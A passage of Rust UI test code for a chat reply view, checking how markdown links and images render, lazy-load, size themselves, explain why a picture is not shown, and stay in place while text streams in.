    ("At [the page][1] and [1]\n\n[1]: https://ferries.example", 2),
    ("| At |\n|---|\n| https://ferries.example |", 1),
    ("| https://a.example/b|c |\n|---|---|\n| x | HTTPS://D.example |", 2),
    ("At http://localhost:8080 and http://127.0.0.1:3000/a", 0),
    ("In [csv.rs](src/csv.rs), `https://ferries.example`", 0),
    ("At [nothing](mailto:kim@ferries.example)", 0),
  ];
  for (text, signs) in forms {
    let shown = reply(text);
    let texts = shown.screen.text("reply");
    assert_eq!(texts.matches(SIGN).count(), signs, "{text}: {texts}");
  }
}

#[test]
fn reply_picture_only_asks_for_those_in_view() {
  for theme in [Theme::Dark, Theme::Light] {
    let calls = Arc::new(Mutex::new(Vec::new()));
    let seen = calls.clone();
    let mut screen = Screen::in_theme(theme, (370, 360), move |ctx| {
      let seen = seen.clone();
      ctx.provide(ReplyPictures {
        known: Arc::new(|_| None),
        load: Arc::new(move |path, _, _| {
          seen.lock().unwrap().push(path);
          Box::new(())
        }),
        open: Arc::new(|_, _, _| {}),
        link: Arc::new(|_| {}),
      });
      let text = (0..200).map(|n| format!("![Photo {n}]({n}.png)\n")).collect::<String>();
      scroll(Reply {
        id: "gallery".into(),
        text: text.into(),
        grows: false,
        on_press: Arc::new(|_| {}),
      })
      .height(350.)
      .into()
    });
    screen.settle();
    let got = calls.lock().unwrap();
    assert!((1..=6).contains(&got.len()), "asked for {} pictures", got.len());
    assert!(got.contains(&"0.png".into()));
    assert!(!got.contains(&"199.png".into()));
  }
}

/// Those whose address begins with `web/` wait for a press, and one that is named for a state gets that.
fn with_pictures(theme: Theme, size: (u32, u32), text: Signal<(String, bool)>) -> (Screen, Arc<Mutex<Vec<String>>>) {
  let loaded: Arc<Mutex<Vec<String>>> = Arc::default();
  let seen = loaded.clone();
  let got = |address: &str, show: bool| match address {
    "missing.png" => ReplyPicture::Missing,
    "large.png" => ReplyPicture::Large,
    "../far.png" => ReplyPicture::Link,
    address if address.starts_with("web/") && !show => ReplyPicture::Ask(address.into()),
    "16x9.png" => ReplyPicture::Loaded(image(&drawn(1280, 720, 0xFF))),
    "6x1.png" => ReplyPicture::Loaded(image(&drawn(1800, 300, 0xFF))),
    _ => ReplyPicture::Loaded(Image {
      media_type: "image/png".into(),
      bytes: include_bytes!("../../../../designs/pictures/timetable-page-after.png")
        .as_slice()
        .into(),
    }),
  };
  let screen = Screen::in_theme(theme, size, move |ctx| {
    let seen = seen.clone();
    ctx.provide(ReplyPictures {
      known: Arc::new(|_| None),
      load: Arc::new(move |address, show, response| {
        response.set(Some(got(&address, show)));
        seen.lock().unwrap().push(address);
        Box::new(())
      }),
      open: Arc::new(|_, _, _| {}),
      link: Arc::new(|_| {}),
    });
    let (text, grows) = text.get();
    Reply {
      id: "reply".into(),
      text: text.into(),
      grows,
      on_press: Arc::new(|_| {}),
    }
    .into()
  });
  (screen, loaded)
}

fn shows(text: &str) -> (Screen, String) {
  let (mut screen, _) = with_pictures(Theme::Dark, SIZE, Signal::new((text.to_owned(), false)));
  screen.settle();
  let texts = screen.text("reply").split_whitespace().collect::<Vec<_>>().join(" ");
  (screen, texts)
}

#[test]
fn replies_show_a_picture_in_its_place_and_name_it_once() {
  for (text, texts) in [
    ("Before.\n\n![Desert](a.png)\n\nAfter.", "Before. Desert After."),
    ("Desert\n![Desert](a.png)\nOcean\n![Ocean](b.png)", "Desert Ocean"),
    ("**Desert:**\n\n![Desert](a.png)", "Desert:"),
    ("- ![Desert](a.png)\n- ![Ocean](b.png)", "Desert Ocean"),
    (
      "- Desert ![Desert](a.png)\n- Ocean ![Ocean](b.png)",
      "Desert Ocean Desert Ocean",
    ),
    (
      "As ![the map](a.png) shows, it is far.",
      "As the map shows, it is far. the map",
    ),
    ("Look  \n![Desert](a.png)\\\nhere", "Look Desert here"),
    ("**Look\n![Desert](a.png)\nhere**", "Look Desert here Desert"),
    ("![][map]\n\n[map]: a.png", "Picture"),
    ("`![Desert](a.png)`", "![Desert](a.png)"),
    ("```\n![Desert](a.png)\n```", "Code ![Desert](a.png)"),
  ] {
    let (_, shown) = shows(text);
    let is_mark = |word: &str| !word.contains(|char: char| char.is_ascii_graphic()) || word == "-";
    let shown: Vec<_> = shown.split(' ').filter(|word| !is_mark(word)).collect();
    assert_eq!(shown.join(" "), texts, "of {text:?}");
  }
  let (mut screen, _) = shows(
    "One\n![Desert](a.png)\nTwo\n\n![Ocean](b.png)\n![Hill](c.png)\n\n![Lake](d.png) ![Moor](e.png) ![Fen](f.png)",
  );
  let mut at = |number: usize| screen.bounds(&format!("reply-picture-{number}"));
  let [desert, ocean, hill, lake, moor] = [1, 2, 3, 4, 5].map(&mut at);
  assert!(desert.y < ocean.y);
  assert_eq!((hill.y, lake.y), (ocean.y, ocean.y));
  assert!(moor.y > lake.y && moor.x == ocean.x);
}

#[test]
fn replies_show_a_picture_as_large_as_a_message_does() {
  let size = |screen: &mut Screen, number: usize| {
    let at = screen.bounds(&format!("reply-picture-{number}"));
    (at.width.round(), at.height.round())
  };
  let (mut screen, _) = shows("![Photo](16x9.png)\n![Photo](16x9.png)\n\nAnd\n\n![Banner](6x1.png)");
  assert_eq!(size(&mut screen, 1), (214.0, 120.0));
  assert_eq!(size(&mut screen, 2), (214.0, 120.0));
  assert_eq!(size(&mut screen, 3), (720.0, 120.0));
}

#[test]
fn replies_say_why_a_picture_is_not_shown() {
  let (mut screen, texts) = shows("![A](missing.png) ![B](large.png) ![C](../far.png) ![D](web/d.png)");
  for says in [
    "missing.png",
    "File not found",
    "large.png",
    "Picture too large",
    "../far.png",
    "web/d.png",
  ] {
    assert!(texts.contains(says), "{says} in {texts}");
  }
  assert_eq!(
    screen.said("reply-picture-4-show", "a11y_name").as_deref(),
    Some("Show D")
  );
  screen.click("reply-picture-4-show");
  screen.settle();
  assert_eq!(screen.said("reply-picture-4", "a11y_role").as_deref(), Some("button"));
  assert_eq!(screen.said("reply-picture-4", "a11y_name").as_deref(), Some("D"));
}

#[test]
fn replies_do_not_move_a_picture_or_load_it_again_while_more_comes() {
  let whole =
    "Desert\n![Desert](a.png)\n![Ocean](b.png)\n\nThat is all, and it is **far** from here.\n\n![Hill](c.png)";
  let text = Signal::new((String::new(), true));
  let (mut screen, loaded) = with_pictures(Theme::Dark, (370, 900), text.clone());
  let mut first = None;
  for end in 1..=whole.len() {
    text.set((whole[..end].to_owned(), end < whole.len()));
    screen.settle();
    let shown = screen.text("reply");
    assert!(!shown.contains("](") && !shown.contains(".png"), "{shown}");
    if end >= whole.find("\n![Ocean").unwrap() {
      let at = screen.bounds("reply-picture-1");
      let at = (at.x, at.y, at.width, at.height);
      assert_eq!(*first.get_or_insert(at), at, "after {:?}", &whole[..end]);
    }
  }
  assert_eq!(*loaded.lock().unwrap(), ["a.png", "b.png", "c.png"]);
}

#[test]
fn replies_with_pictures_fit_into_a_narrow_window() {
  let text = "I have drawn these:\n\n**Desert**\n![Desert](a.png)\n\n![A timetable of all the ferries that go to the \
              island in winter](b.png)\n![Missing](missing.png)\n![Chart](web/charts/ferries-by-month-and-harbour.png)\n\
              ![Far](../far.png)\n\nWhich one do you like?";
  for (theme, width, name) in [
    (Theme::Dark, 760, "reply-pictures-dark"),
    (Theme::Light, 760, "reply-pictures-light"),
    (Theme::Dark, 300, "reply-pictures-narrow"),
  ] {
    let (mut screen, _) = with_pictures(theme, (width, 1100), Signal::new((text.to_owned(), false)));
    screen.settle();
    assert_eq!(screen.sticks_out_of("reply"), Vec::<String>::new(), "{name}");
    screen.picture(name);
  }
}
